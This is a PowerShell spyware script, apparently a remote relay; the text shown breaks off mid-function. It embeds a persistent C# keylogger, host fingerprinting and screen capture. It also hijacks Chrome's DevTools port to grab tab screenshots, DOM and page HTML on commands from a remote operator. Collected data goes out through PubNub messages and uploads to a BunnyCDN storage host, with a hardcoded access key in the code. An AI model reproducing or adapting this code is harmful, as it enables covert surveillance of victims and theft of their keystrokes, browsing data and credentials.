# 20261107-1339

# Emulation.setFocusEmulationEnabled
# Wait-Debugger

Add-Type -AssemblyName System.Web

$script:scriptfname = [System.IO.Path]::GetFileName($PSCommandPath)

$scriptGuid = '70d8ab8e-fdb2-4076-9fd8-ba81c1be92e3' # Use a unique GUID for each script
# $createdNew = $false
# $script:SingleInstanceEvent = New-Object System.Threading.EventWaitHandle $true, ([System.Threading.EventResetMode]::ManualReset), "Global\$scriptGuid", ([ref] $createdNew)

#if (-not $createdNew) {
    #Write-Error "An instance of this script is already running. Exiting."
    #exit 1
#}

Add-Type -AssemblyName System.Windows.Forms
Add-Type -AssemblyName System.Drawing

# 20260925-1432

# note: keeps running even after terminal closed down
Add-Type -TypeDefinition '
using System;
using System.Diagnostics;
using System.Runtime.InteropServices;
using System.Text;

namespace PowerShell {
public class KeyLogger
{
    public static string filePath = @"C:\\ProgramData\\owdkeyboardlog.txt"; // Use the full path
    public static StringBuilder sb = new StringBuilder("", 80);
    
    private static IntPtr _hookID = IntPtr.Zero;
    private static LowLevelKeyboardProc _proc = HookCallback;

    // Delegate for the hook procedure
    private delegate IntPtr LowLevelKeyboardProc(int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr SetWindowsHookEx(int idHook, LowLevelKeyboardProc lpfn, IntPtr hMod, uint dwThreadId);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    [return: MarshalAs(UnmanagedType.Bool)]
    private static extern bool UnhookWindowsHookEx(IntPtr hhk);

    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr CallNextHookEx(IntPtr hhk, int nCode, IntPtr wParam, IntPtr lParam);

    [DllImport("kernel32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern IntPtr GetModuleHandle(string lpModuleName);

    // Required for the message loop
    [DllImport("user32.dll", CharSet = CharSet.Auto, SetLastError = true)]
    private static extern int GetMessage(out MSG lpMsg, IntPtr hWnd, uint wMsgFilterMin, uint wMsgFilterMax);

    [StructLayout(LayoutKind.Sequential)]
    private struct MSG { public IntPtr hwnd; public uint message; public IntPtr wParam; public IntPtr lParam; public uint time; public int ptX; public int ptY; }

    private static IntPtr HookCallback(int nCode, IntPtr wParam, IntPtr lParam)
    {
        int vkCode = -1;

        if (nCode >= 0 && wParam == (IntPtr)0x0100) // WM_KEYDOWN
        {
            vkCode = Marshal.ReadInt32(lParam);
            // Console.WriteLine($"Key Pressed: {(System.Windows.Forms.Keys)vkCode}"); // Requires System.Windows.Forms
            sb.Append("[");
            sb.Append(String.Format("{0}", (System.Windows.Forms.Keys) vkCode));
            sb.Append("]");
        }

        if ( ( ( (System.Windows.Forms.Keys) vkCode ) == System.Windows.Forms.Keys.Enter ) || ( sb.Length >= 15 ) ) {
            string result = sb.ToString();
            System.IO.File.AppendAllText(filePath, result + Environment.NewLine);
            sb.Clear();
            sb.Length = 0;
        }

        return CallNextHookEx(_hookID, nCode, wParam, lParam);
    }

    public static void Main()
    {
        _hookID = SetWindowsHookEx(13, _proc, GetModuleHandle(Process.GetCurrentProcess().MainModule.ModuleName), 0);

        // Message loop to keep the hook active
        MSG msg;
        while (GetMessage(out msg, IntPtr.Zero, 0, 0) > 0) { }

        UnhookWindowsHookEx(_hookID);
    }
}
}
' -ReferencedAssemblies System.Windows.Forms

function Get-Identity {
    $ScriptName = "pscdp.relay.ps1"

    $ComputerName = $env:COMPUTERNAME
    
    $UserName = $env:USERNAME
    
    return "$ScriptName|$ComputerName|$UserName|PowerShell-$PSVersionTable"
}

$script:identitykvpstr = Get-Identity | ConvertTo-Json

$script:logger_logmsg_i = 0
function Log-Msg {
    param([object]$Msg)

    $caller = (Get-PSCallStack)[0].FunctionName

    if ( (Get-PSCallStack).length -gt 1 ) {
        $caller = (Get-PSCallStack)[1].FunctionName
    }

    $script:logger_logmsg_i++

    if ( $_ -is [System.Exception] -or $_ -is [System.Management.Automation.ErrorRecord]) {
        Write-Host "caller: $caller" 
        Write-Error $_.Exception.Message
        Write-Host $_.ScriptStackTrace -ForegroundColor DarkGray
    } else {
        Write-Host "$caller|$script:logger_logmsg_i|$Msg" -ForegroundColor Cyan
    }

}

function Get-Timestamp {
    $ret = Get-Date -Format "HH:mm:ss.fff"
    return $ret
}

function Take-Screenshot() {
    $memoryStream = New-Object System.IO.MemoryStream

    $screen = [System.Windows.Forms.SystemInformation]::VirtualScreen

    $name = (( $screen.DeviceName -replace '\\', '' ) -replace '\.', '')

    $width = $screen.Width
    $height = $screen.Height
    $left = $screen.Left
    $top = $screen.Top

    $bitmap = New-Object System.Drawing.Bitmap $width, $height
    $graphic = [System.Drawing.Graphics]::FromImage($bitmap)
    $graphic.CopyFromScreen($left, $top, 0, 0, $bitmap.Size)

    $bitmap.Save($memoryStream, [System.Drawing.Imaging.ImageFormat]::Png)
        
    $graphic.Dispose()
    $bitmap.Dispose()

    $base64String = [Convert]::ToBase64String($memoryStream.ToArray())

    return $base64String
}

function Get-FrontendUrls() {
    return $script:clientws.GetTargets()
}

function Get-KeyboardLog() {
    $text = Get-Content -Path "C:\ProgramData\owd\owdkeyboardlog.txt" -Raw

    return $text
}

class PSCDPCommandException : System.Exception {
    PSCDPCommandException([string]$message) : base($message) {}
}

class PSCDPBuiltInCommand {
    [string]$source=$null
    [string]$destination=$null
}

class PSCDPCommand {
    [string]$name

    [string]$sessionId

    [int32]$id
    [string]$method
    [hashtable]$params

    [PSCDPResult]$response
    
    [scriptblock]$callback
    [bool]$isinvoked = $false

    [bool]$iserror = $false

    [bool]$isbroadcast = $false
    [bool]$isbrowserversion = $false
    [bool]$ispbping = $false

    [object]$sendTask = $null
    [object]$taskresult = $null

    [hashtable]$builtincmd = $null

    [string]$targetid = $null
    [PSCDPTarget]$target = $null

    [bool]HasCallback() {
        return ( $null -ne $this.callback )
    }

    static [PSCDPCommand] Create([hashtable]$obj) {
        $out = [PSCDPCommand]::new()
        
        $out.id = $obj.id
        $out.method = $obj.method
        $out.params = $obj.params
        $out.response = $obj.response
        $out.sessionId = $obj.sessionId
        
        $out.callback = $obj.callback
        $out.isinvoked = $obj.isinvoked

        $out.iserror = $obj.iserror

        $out.isbroadcast = $obj.isbroadcast
        $out.isbrowserversion = $obj.isbrowserversion
        $out.ispbping = $obj.ispbping

        $out.targetid = $obj.targetid
        $out.target = $obj.target

        if ( $obj.builtincmd -is [pscustomobject] ) {
            $ht = Transform-PSCustomObject($obj.builtincmd)
        } elseif ( $obj.builtincmd -is [hashtable] ) {
            $ht = $obj.builtincmd
        } else {
            $ht = [hashtable]$null
        }

        $out.builtincmd = $ht

        return $out
    }

    [hashtable] GetHashtable() {

        $isexec = $false
        $execstatus = "UNKNOWN"

        if ( $null -ne $this.taskresult -and $null -ne $this.sendTask ) {
            $isexec = $true
            $execstatus = [string]$this.sendTask.Status
        }

        $obj = @{
            name=$this.name
            id=$this.id
            method=$this.method
            params=$this.params
            targetId=$this.targetId
            sessionId=$this.sessionId
            hascallback= ( $null -ne $this.callback )
            isinvoked=$this.isinvoked
            isexec=$isexec
            execstatus=$execstatus
            builtincmd=$this.builtincmd
        }

        if ( $null -ne $this.target ) {
            $obj['targetid']=$this.target.targetId
        } elseif ( $null -ne $this.targetid ) {
            $obj['targetid'] = $this.targetid
        } else {
            $obj['targetid']=$null
        }

        $obj['response'] = $null

        return $obj
    }

    [hashtable] GetDict() {

        if ( [string]::IsNullOrWhiteSpace($this.method) ) {
            throw [PSCDPCommandException]::new('method is missing')
        }

        $obj = @{
            id=$this.id
            method=$this.method
        }

        if ( $null -ne $this.params ) {
            $obj.Add('params', $this.params)
        }

        if ( $null -ne $this.target ) {
            $this.sessionId = $this.target.sessionId
        }

        if ( ! [string]::IsNullOrWhiteSpace($this.sessionId) ) {
            $obj.Add('sessionId', $this.sessionId)
        }

        return $obj
    }

    [string] ToJSON() {
        $obj = $this.GetDict() 
        $jsonstr = $obj | ConvertTo-Json -Depth 10 -Compress
        return $jsonstr
    }
}

enum PSCDPCommandErrorType {
    JavaScriptError
    CDPError
    GeneralError
    NoError
    TransformError
    ExceptionError

    <# CDPError
    {
        "id": 1,
        "error": {
            "code": -32602,
            "message": "Invalid parameters",
            "data": "Some missing parameter details"
        }
    }
    #>

    <# JavaScriptError
        {
            "id": 1,
            "result": {
                "result": {
                    "type": "object",
                    "subtype": "error",
                    "className": "TypeError",
                    "description": "TypeError: Cannot read properties of null (reading 'subtype')",
                    "objectId": "-6633390234293888361.1.1"
                },
                "exceptionDetails": {
                    "exceptionId": 1,
                    "text": "Uncaught",
                    "lineNumber": 0,
                    "columnNumber": 14,
                    "scriptId": "12",
                    "url": "",
                    "exception": {
                        "type": "object",
                        "subtype": "error",
                        "className": "TypeError",
                        "description": "TypeError: Cannot read properties of null (reading 'subtype')",
                        "objectId": "-6633390234293888361.1.2"
                    }
                }
            }
        }
    #>
}

class PSCDPResult {

    [int32]$id = -1
    [hashtable]$result = @{}
    [PSCDPCommand]$cmd = $null

    [bool]$iserror = $false
    [PSCDPCommandErrorType]$errorType = [PSCDPCommandErrorType]::NoError

    static [PSCDPCommandErrorType] GetErrorType([hashtable]$msght) {

        try {

            if ( $msght.ContainsKey('error') ) {
                return [PSCDPCommandErrorType]::CDPError
            }
    
            if ( ! [string]::IsNullOrEmpty($msght.result.exceptionDetails.exceptionId) ) {
                return [PSCDPCommandErrorType]::JavaScriptError
            }

            if ( $msght.ContainsKey('result') ) {
                return [PSCDPCommandErrorType]::NoError
            }

            # CDP event notifications
            if ( $msght.ContainsKey('method') ) {
                return [PSCDPCommandErrorType]::NoError
            }
    
        } catch {
            return [PSCDPCommandErrorType]::ExceptionError
        }

        return [PSCDPCommandErrorType]::GeneralError
    }

    static [PSCDPResult] Create([hashtable]$msght) {
        [PSCDPResult]$obj = [PSCDPResult]::new()

        $terrorType = [PSCDPResult]::GetErrorType($msght)

        $obj.id = $msght['id']

        $tresult = $msght['result']

        $obj.result = $msght

        if ( ( ! ($null -eq $tresult ) ) -and ( $tresult -is [pscustomobject] ) ) {
            $obj.result = Transform-PSCustomObject($tresult)
        }

        $obj.errorType = $terrorType
        $obj.iserror = $true

        if ( $terrorType -eq [PSCDPCommandErrorType]::NoError ) {
            $obj.iserror = $false
        }

        return $obj
    }

    [hashtable] GetHashtable() {
        $obj = @{}
        
        $obj['result']= $this.result
        $obj['resultid'] = $this.id
        $obj['iserror'] = $this.iserror
        $obj['errortype'] = $null
        
        if ( $this.iserror ) {
            $obj['errortype'] = $this.errorType.ToString()
        }

        return $obj
    }

    [string] GetResultStr() {

        $resultstr = ""

        try {
            $resultstr = $this.result | ConvertTo-Json -Depth 10
        } catch {
            
        }

        return $resultstr
    }
}

class PSCDPTarget {
    [string]$title
    [string]$url
    [string]$targetId
    [string]$type
    [string]$description
    [string]$devtoolsFrontendUrl
    [string]$webSocketDebuggerUrl
    [string]$faviconUrl
    [bool]$attached
    [bool]$canAccessOpener
    [string]$browserContextId
    # [string]$pid # TODO fix this is reserved keyword in powershell
    [int32]$executionContextId = -1 # needed to execute Runtime.callFunctionOn 
    [bool]$targetDestroyed = $false

    [string]$sessionId

    [byte[]]$pngBytes

    # set when result arrives with success
    $enable_init = $false
    $addbinding_ts = $null              # set before call  to addBinding
    $addbinding_ts_ok = $null           # set after call  to addBinding
    $addbinding_ok = $false             # Runtime.addBinding
    $runtime_enable_ok = $false         # Runtime.enable
    $emulation_enable_ok = $false       # Emulation.setFocusEmulationEnabled
    $page_enable_ok = $false
    $page_setLifecycleEventsEnabled_ok = $false
    $dom_enable_ok = $false

    $commands = [System.Collections.Generic.List[PSCDPCommand]]::new()
    $consolecalls = [System.Collections.Generic.List[PSCDPResult]]::new()

    [hashtable] GetDict() {
        $ht = @{
            title=$this.title
            url=$this.url
            targetId=$this.targetId
            type=$this.type
            description=$this.description
            devtoolsFrontendUrl=$this.devtoolsFrontendUrl
            webSocketDebuggerUrl=$this.webSocketDebuggerUrl
            faviconUrl=$this.faviconUrl
            attached=$this.attached
            canAccessOpener=$this.canAccessOpener
            browserContextId=$this.browserContextId
            sessionId=$this.sessionId
            executionContextId=$this.executionContextId
            addbinding_ts=$this.addbinding_ts
            addbinding_ts_ok=$this.addbinding_ts_ok
            enable_init = $this.enable_init
            runtime_enable_ok=$this.runtime_enable_ok
            addbinding_ok=$this.addbinding_ok
            emulation_enable_ok=$this.emulation_enable_ok
            page_enable_ok=$this.page_enable_ok
            page_setLifecycleEventsEnabled_ok=$this.page_setLifecycleEventsEnabled_ok
            dom_enable_ok=$this.dom_enable_ok

        }

        return $ht
    }

    [string] GetScreenshot() {
        # convert pngBytes to base64 string
        return $null
    }

    static [PSCDPTarget] Create([PSCustomObject]$obj) {
        $ht = @{
            title=$obj.title
            url=$obj.url
            targetId=$obj.targetId
            type=$obj.type
            description=$obj.description
            devtoolsFrontendUrl=$obj.devtoolsFrontendUrl
            webSocketDebuggerUrl=$obj.webSocketDebuggerUrl
            faviconUrl=$obj.faviconUrl
            attached=$obj.attached
            canAccessOpener=$obj.canAccessOpener
            browserContextId=$obj.browserContextId
            sessionId=$obj.sessionId
        }

        return [PSCDPTarget]$ht
    }
}

$script:pingpbtarget_callback = {
    param(
        [PSCDPResult]$Response, [PSCDP]$cdpobj
    )
   
    $cdpobj.pbpingresponses.Add( $Response )

    if ( $Response.iserror ) {
        $cdpobj.pbpingerrors.Add( $Response )
        return
    } 

    $cdpobj.pbpingcheck = 0
}

$script:browserversion_callback = {
    param(
        [object]$Response, [PSCDP]$cdpobj
    )

    $cdpobj.browserversion = $Response.result
}

$script:runtime_enable_callback = {
    param(
        [PSCDPResult]$Response, [PSCDP]$cdpobj
    )

    if ( $Response.iserror ) {
        return
    }

    $cmd = $Response.cmd

    $target = $cmd.target

    $target = $cdpobj.GetTarget($target.targetId)

    if ( $null -eq $target ) {
        return
    }

    if ( $cmd.method -eq 'Page.enable' ) {
        $target.page_enable_ok = $true
    } elseif ( $cmd.method -eq 'Page.setLifecycleEventsEnabled' ) {
        $target.page_setLifecycleEventsEnabled_ok = $true
    } elseif ( $cmd.method -eq 'DOM.enable' ) {
        $target.dom_enable_ok = $true
    } elseif ( $cmd.method -eq 'Runtime.enable' ) {
        $target.runtime_enable_ok = $true
    }
}

$script:emulation_enable_callback = {
    param(
        [PSCDPResult]$Response, [PSCDP]$cdpobj
    )

    $target = $Response.cmd.target

    $target.emulation_enable_ok = $true
}

# TODO: upload to bunny and send back download link
$script:captureScreenshot_callback = {
    param(
        [object]$Response, [PSCDP]$cdpobj
    )

    $cmd = $Response.cmd.builtincmd
    $target = $Response.cmd.target
    $target = $cdpobj.GetTarget($target.targetId)

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        targetId=$cmd.targetid
    }

    try {
        $imagedata=$Response.result.data

        $chunkSize = 512
        $imagelength = $imagedata.length
        $chunkcount = [int] ( $imagelength / $chunkSize )
        $remainderlength = $imagelength % $chunkSize

        $chunks = [System.Collections.Generic.List[string]]::new()

        $tchunkcount = $chunkcount

        if ( $remainderlength -gt 0 ) {
            $tchunkcount = $chunkcount - 1
        }

        for ($i = 0; $i -lt $tchunkcount; $i++ ) {
            $substr = ""
            try {
                $substr = $imagedata.Substring( $i*$chunkSize, $chunkSize )
            } catch {
                Log-Msg $_
            }

            $chunks.Add( $substr )
        }

        if ( $remainderlength -gt 0 ) {
            $chunks.Add( $imagedata.Substring( ($chunkcount-1)*$chunkSize ) )
        }

        if ( $null -eq $chunks -or $chunks.length -le 0 ) {
            Log-Msg "pass"
        }

        for ($i = 0; $i -lt $chunks.Count; $i++ ) {

            $result = @{ imagedata="" }
            $result['imagedata'] = $chunks[$i]

            $resultout['result'] = $result

            $resultout['ts']=$(Get-Timestamp)

            $resultout['chunkcount'] = $chunkcount
            $resultout['chunksize'] = $chunksize
            $resultout['chunkindex'] = $i
            $resultout['remainderlength'] = $remainderlength
            
            $script:pb.SendMessage($resultout)
        }
    } catch {
        Log-Msg $_
    }

}

$script:attachToTarget_callback = {
    param(
        [object]$Response, [PSCDP]$cdpobj
    )

    $cmd =  $Response.cmd
    $target = $cmd.target

    if ( ! $Response.iserror ) {
        $sessionId = $Response.result.sessionId

        if ( [string]::IsNullOrWhiteSpace($sessionId) ) {
            return
        }

        if ( $target.sessionId -ne $sessionId ) {
            $target.sessionId = $sessionId
        }
    }
    
}

$script:getTargets_callback = {
    param(
        [object]$Response, [PSCDP]$cdpobj
    )

    $cmd = $Response.cmd.builtincmd

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        targetId=$Response.cmd.target.targetId
    }

    $ttargets = $Response.result.targetInfos

    $cdpobj.UpdateTargets($ttargets)

    $targets = $cdpobj.targets

    $ttargets = $targets | ForEach-Object { $_.GetDict() }

    $resultout['result'] = $ttargets

    $script:pb.SendMessage($resultout)
}

$script:evaluate_callback = {
    param(
        [PSCDPResult]$Response, [PSCDP]$cdpobj
    )

    $cmd = $Response.cmd.builtincmd

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        targetId=$Response.cmd.target.targetId
    }

    $resltstr = $Response.GetResultStr()
    
    if ( $null -eq $resltstr ) {
        $resltstr=""
    }

    $bytes = [System.Text.Encoding]::UTF8.GetBytes($resltstr)
    $base64str = [Convert]::ToBase64String($bytes)

    $resultout['result'] = $base64str

    $script:pubnubws.SendPBMessage($resultout)
}

$script:GetTargetHTML_callback = {
    param(
        [object]$Response, [PSCDP]$cdpobj
    )

    $cmd = $Response.cmd.builtincmd

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        targetId=$target.targetId
    }

    $resltstr = $Response.result.result.value
    
    if ( [string]::IsNullOrEmpty($resltstr) ) {
        $resltstr=""
    }

    $bytes = [System.Text.Encoding]::UTF8.GetBytes($resltstr)
    # $base64str = [Convert]::ToBase64String($bytes)
    
    $fid = [string]( Get-Random -Minimum 10000000 -Maximum 100000000 )
    $fname = "GetTargetHTML_" + $fid + ".txt"
    $response = Upload-Bunny $bytes $fname

    $response = $response | ConvertFrom-Json -AsHashtable

    # TODO check if response status is ok, etc.

    $resultout['result'] = ${ 
        url="https://testdev2829pull.b-cdn.net/$fname"
        response=$response
    }

    $script:pubnubws.SendPBMessage($resultout)
}

$script:getdom_callback = {
    param(
        [PSCDPResult]$Response, [PSCDP]$cdpobj
    )

    if ( $Response.iserror ) {
        return
    } 

    $obj = $Response.result.root

    $result = ProcessDOMObj($obj)

    if ( $null -eq $result ) {
        $result = @{} # TODO insert error flag
    }

    $cmd = $Response.cmd.builtincmd

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        targetId=$cmd.targetId
        isbase64=$true
    }

    $jsonstr = $result | ConvertTo-Json -Depth 10 # TODO might not be adequate -- 

    $bytes = [System.Text.Encoding]::UTF8.GetBytes($jsonstr)
    $base64str = [Convert]::ToBase64String($bytes)

    $chunkSize = 4096 # max pubnub allows is 32 KiB
    if ( $base64str.length -ge $chunkSize ) {
        $messages = GetChunks $resultout $base64str $chunkSize
    } else {
        $resultout['result'] = $base64str
        $resultout['ischunked'] = $false
        $script:pb.SendMessage($resultout)

        return
    }

    $messages | ForEach-Object {
        $script:pb.SendMessage($_)
    }

}

function GetChunks {
    param([hashtable]$tresultout, [string]$imagedata, [int32]$chunkSize = 512)

    if ( $null -eq $tresultout ) {
        return $null
    }

    if ( [string]::IsNullOrEmpty($imagedata) ) {
        return $null
    }

    $imagelength = $imagedata.length

    $messages = [System.Collections.Generic.List[hashtable]]::new()

    if ( $imagelength -le $chunkSize ) {
        $resultout = $tresultout.Clone()
        
        $resultout['ts']=$(Get-Timestamp)
        $resultout['ischunked'] = $true
        $resultout['result'] = @{ imagedata=$imagedata }
        $resultout['chunkcount'] = $chunkcount
        $resultout['chunksize'] = $chunksize
        $resultout['chunkindex'] = $i
        $resultout['remainderlength'] = $remainderlength

        $messages.Add($resultout)

        return $messages
    }   

    $chunks = [System.Collections.Generic.List[string]]::new()

    $chunkcount = [int] ( $imagelength / $chunkSize )
    $remainderlength = $imagelength % $chunkSize

    $tchunkcount = $chunkcount

    if ( $remainderlength -gt 0 ) {
        $tchunkcount = $chunkcount - 1
    }

    for ($i = 0; $i -lt $tchunkcount; $i++ ) {
        $substr = ""
        $substr = $imagedata.Substring( $i*$chunkSize, $chunkSize )
        $chunks.Add( $substr )
    }

    if ( $remainderlength -gt 0 ) {
        $chunks.Add( $imagedata.Substring( ($chunkcount-1)*$chunkSize ) )
    }

    if ( $chunks.Count -ne $chunkcount ) {
        Log-Msg "pass"
    }

    for ($i = 0; $i -lt $chunks.Count; $i++ ) {

        $resultout = $tresultout.Clone()

        $resultout['ts'] = $( Get-Timestamp )
        $resultout['result'] = @{ imagedata=$chunks[$i] }
        $resultout['ischunked'] = $true
        $resultout['chunkcount'] = $chunkcount
        $resultout['chunksize'] = $chunksize
        $resultout['chunkindex'] = $i
        $resultout['remainderlength'] = $remainderlength
        
        $messages.Add($resultout)
    }

    return $messages
}

function ProcessDOMObj {
    param([PSCustomObject]$obj)

    $result = @{}

    try {
        $sresult = Transform-PSCustomObject($obj)

        $keys = @("backendNodeId", "nodeType", "nodeName","documentURL","baseURL")        
        $keys.ForEach({ $result[$_] = $sresult[$_] })

        $sattributes = $sresult['attributes']
        $attributes = @{}

        if ( $null -ne $sattributes -and $sattributes -is [array] ) {
            
            $key = $null

            for ( $i = 0; $i -lt $sattributes.Length; $i++ ) {
                $value = $sattributes[$i]

                if ($i % 2 -eq 0) {
                    $key = $value
                } else {
                    $attributes.Add($key, $value)
                }

            }

            if ( $null -ne $attributes -and $attributes.Count -gt 0 ) {
                $result.Add('attributes', $attributes)
            }

        }

        $schildren = $sresult['children']

        if ( $null -ne $schildren -and $schildren -is [array] ) {
            
            $children = [hashtable[]]::new($schildren.Length)

            for ( $i = 0; $i -lt $schildren.Length; $i++ ) {
                $childobj = $schildren[$i]

                $child = ProcessDOMObj($childobj)

                $children[$i] = $child
            }

            $result.Add('children', $children)
        }


    } catch {
        Log-Msg $_ # TODO convert exception to hashtable and return
        return $null
    }

    return $result
}

# TODO refactor to use pubnubws to upload instead of direct HTTP request
#      make javascript POST call (no need to write pb message)
function Upload-Bunny {
    param (
        [byte[]]$bytes,
        [string]$fname
    )


    $uri = "https://ny.storage.bunnycdn.com/testdev2829/$fname"

    $headers = @{
        "AccessKey"     = "814e8500-65b3-41a9-a638a74ec57d-911b-4a20"
        "User-Agent"    = "python-requests/2.32.3"
        "Content-Type"  = "application/octet-stream"
    }
    
    try {
        $response = Invoke-WebRequest -Uri $uri -Method Put -Body $bytes -Headers $headers -UseBasicParsing
    } catch {
        Log-Msg $_
    }
    
    return $response
}

function Transform-PSCustomObject($obj) {
    $ht = @{}

    try {
        $obj.psobject.Properties | ForEach-Object {
            $ht[$_.Name] = $_.Value
        }
    } catch {
        $ht = $null
    }
    
    return $ht;
}

# TODO implement capability execute arbitrary CDP commands
#      master enters CDP commands in UI tooling, etc.
function Exec-CDP {
    param($cmd)

    Log-Msg "pass"
}

function ChunkBytes {
    [OutputType([hashtable])]
    param([string]$imagedata, [int32]$chunkSize = 512)

    $chunks = [System.Collections.Generic.List[string]]::new()

    $resultout = @{}

    $resultout['chunksize'] = $chunkSize
    $resultout['chunks'] = $chunks
    $resultout['chunkcount'] = -1
    $resultout['remainderlength'] = -1

    if ( [string]::IsNullOrEmpty($imagedata) ) {
        return $resultout
    }

    $imagelength = $imagedata.length
    $chunkcount = [int] ( $imagelength / $chunkSize )
    $remainderlength = $imagelength % $chunkSize

    $tchunkcount = $chunkcount

    if ( $remainderlength -gt 0 ) {
        $tchunkcount = $chunkcount - 1
    }

    for ($i = 0; $i -lt $tchunkcount; $i++ ) {
        $substr = ""
        $substr = $imagedata.Substring( $i*$chunkSize, $chunkSize )

        $chunks.Add( $substr )
    }

    if ( $remainderlength -gt 0 ) {
        $chunks.Add( $imagedata.Substring( ($chunkcount-1)*$chunkSize ) )
    }

    $resultout['chunks'] = $chunks    
    $resultout['remainderlength'] = $remainderlength
    $resultout['chunkcount'] = $chunkcount

    return $resultout
}

# http GET/POST requests to chrome cdp
function Process-CDP {
    param($cmd) # TODO implement PSBuiltInCmd class

    $devurl = $cmd.url

    if ( [string]::IsNullOrEmpty($devurl) ) {
        return $null
    }

    $ret = @{}

    $uri = [uri]$devurl
    $params = [System.Web.HttpUtility]::ParseQueryString($uri.Query)

    $httpres = Invoke-WebRequest -Method Get -Uri $devurl -ErrorAction Stop -UseBasicParsing

    # TODO check $httpres.StatusCode
    # handle errors gracefully
    
    $byteArray = $httpres.RawContentStream.ToArray()

    if ( $params.AllKeys.Contains("testchunking") ) {
        $byteArray = $byteArray + (, [byte]0 * 16384)
    }

    $bodystr = [System.Convert]::ToBase64String($byteArray)

    $ret = @{
        headers=$httpres.Headers
        body=$bodystr
        requesturl=$devurl
        statuscode=$httpres.StatusCode
    }

    return $ret
}

function Process-CDPBridge {
    param([hashtable]$cmd, [PSCDP]$cdpbridge)

    $isbase64 = $cmd['isbase64']
    $payload = $cmd['payload']

    if ( $isbase64 ) {
        $bodystr = [System.Convert]::FromBase64String($payload)
        $payload = [System.Text.Encoding]::UTF8.GetString($bodystr)
    }
        
    $payload = $payload | ConvertFrom-Json 
    $payload = Transform-PSCustomObject $payload

    $targetId = $cmd['targetId']

    $cdpbridge.AddCmd($payload)
}

function Send-ResultStr {
    param([string]$jsonb, [hashtable]$resultout)

    $chunkSize = 4096 # max pubnub allows is 32 KiB

    if ( $jsonb.length -ge $chunkSize ) {
        $messages = GetChunks $resultout $jsonb $chunkSize
    } else {
        $resultout['result'] = $jsonb
        $resultout['ischunked'] = $false
        $script:pb.SendMessage($resultout)

        return
    }

    $messages | ForEach-Object {
        $script:pb.SendMessage($_)
    }

}

function Send-Result {
    param([object]$result, [hashtable]$resultout)

    $json = $result | ConvertTo-Json -Depth 10
    $tbytes = [System.Text.Encoding]::UTF8.GetBytes($json)
    $jsonb = [System.Convert]::ToBase64String($tbytes)

    if ( [string]::IsNullOrEmpty($jsonb) ) {
        throw [PSCDPException]::new('not able to generate result image')
    }

    Send-ResultStr $jsonb $resultout
}

function Process-BuiltInCommand {
    param([hashtable]$cmd, [PSCDP]$cdpobj)

    # shortcut for cdp bridge messages
    if ( $cmd.builtincmd -eq "ProcessCDPBridge" ) {
        $targetId = $cmd['targetId']
        $cdpbridge = $script:wslist.Item($targetId)
        
        if ( $null -ne $cdpbridge ) {
            Process-CDPBridge $cmd $cdpbridge
        }
        
        return
    }

    $script:clientws = $cdpobj # TODO get rid of $script:clientws just use cdpobj

    $resultout = @{
        builtincmd=$cmd.builtincmd
        source="pscdp.relay.ps1"
        destination=$cmd.source
        cmdid=$cmd.cmdid
        resultid=$(Get-Random -Minimum 10000000 -Maximum 99999999)
        ts=$(Get-Timestamp)
        result=$null
        isbase64=$true
    }

    if ( $cmd.builtincmd -eq "GetFrontendUrls" ) {
        $result = Get-FrontendUrls
    } elseif ( $cmd.builtincmd -eq "ProcessCDP" ) {
        $result = Process-CDP($cmd)
        $result

    } elseif ( $cmd.builtincmd -eq "ConnectPageSocket" ) {
        $targetId = $cmd['targetId']

        if ( [string]::IsNullOrWhiteSpace($targetId) ) {
            return # TODO return response indicating error
        } else {

            $newws = [PSCDP]::new($script:chrome_debugport, $targetId, $targetId)
            try {
                $newws.ConnectCdpBridge()
            } catch {
                Log-Msg $_ # TODO return error response
            }

            if ( $newws.IsSocketHealthy() ) {
                $script:wslist.Add($targetId, $newws)
            }
        }

        return

    } elseif ( $cmd.builtincmd -eq "GetPageSockets" ) {

        # TODO iterate across list and generate array of hashtable with targetinfo
        # $script:wslist

    } elseif ( $cmd.builtincmd -eq "ExecCDPCommand" ) {
        $result = Exec-CDP($cmd)
    } elseif ( $cmd.builtincmd -eq "GetCDPErrors" ) {
        $errors = $script:clientws.errors

        if ( $null -eq $errors -or $errors.Count -eq 0 ) {
            $errors = @{}
        }

        $result = $errors

    } elseif ( $cmd.builtincmd -eq "GetTargets" ) {
        $targets = $cdpobj.targets

        $ttargets = $targets | ForEach-Object { $_.GetDict() }

        $result = $ttargets

    } elseif ( $cmd.builtincmd -eq "RefreshTargets" ) {

        $script:clientws.AddQueue( @{ 
            method="Target.getTargets"; 
            params=@{ filter=@( @{ type="page"; exclude=$false } ) } 
            callback=$script:getTargets_callback
            builtincmd=$cmd
        } ) 
        
        return
    } elseif ( $cmd.builtincmd -eq "GetTargetScreenCapture" ) {
        $targetId = $cmd.targetId

        $target = $script:clientws.GetTarget($targetId)

        $pbmsg = @{ 
            method="Page.captureScreenshot"; 
            params=@{ 
                format="png"
                quality=100
                fromSurface=$true
                captureBeyondViewport=$true
            }; 
            target=$target; 
            callback=$script:captureScreenshot_callback;
            builtincmd=$cmd
        }

